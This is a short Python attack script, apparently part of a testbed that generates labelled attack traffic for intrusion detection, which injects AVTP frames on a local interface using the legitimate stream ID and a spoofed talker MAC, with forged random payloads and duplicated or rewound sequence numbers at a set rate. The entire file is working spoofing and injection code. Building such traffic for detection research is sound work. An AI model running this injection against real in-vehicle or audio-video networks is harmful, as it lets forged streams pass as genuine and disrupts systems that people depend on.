#!/usr/bin/env python3
"""AVTP frame injection (F_I), masquerading.
Injects frames with the legitimate stream_id and a spoofed talker MAC, so they cannot be told
apart from the real stream at L2. The malicious content is the payload (forged media) and the
sequence anomalies (duplicated or rewound sequence numbers). Injection rate = ratio x benign
stream rate.

Usage: sudo python3 attacks/avtp_injection.py --level 2 --seconds 20
"""
import _boot, argparse, random
import config as C, common as m

def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--level", type=int, default=2, choices=[1, 2, 3, 4])
    ap.add_argument("--seconds", type=float, default=20)
    ap.add_argument("--iface", default=C.IFACE)
    a = ap.parse_args()
    ratio = C.LEVELS["F_I"][a.level]["inject_ratio"]
    rate = max(1.0, ratio * C.AVTP_RATE_HZ)
    tx = m.Sender(a.iface)
    st = {"seq": random.randint(0, 255)}
    def shot():
        # sequence anomaly: reuse the same seq (duplicate) with probability 0.5, otherwise rewind
        if random.random() < 0.5: s = st["seq"]
        else: s = (st["seq"] - random.randint(1, 4)) & 0xff
        payload = bytes(random.getrandbits(8) for _ in range(16))   # forged media
        tx.send(m.avtp_frame(s, src_mac=C.TALKER_MAC, stream_id=C.AVTP_STREAM_ID,
                             payload=payload, tag=C.TAG["F_I"]))
        st["seq"] = (st["seq"] + 1) & 0xff
    n = m.pace(rate, a.seconds, shot); tx.close()
    print(f"[F_I] level{a.level} ratio={ratio} (~{rate:.0f}/s) -> {n} frames in {a.seconds}s")

if __name__ == "__main__":
    main()
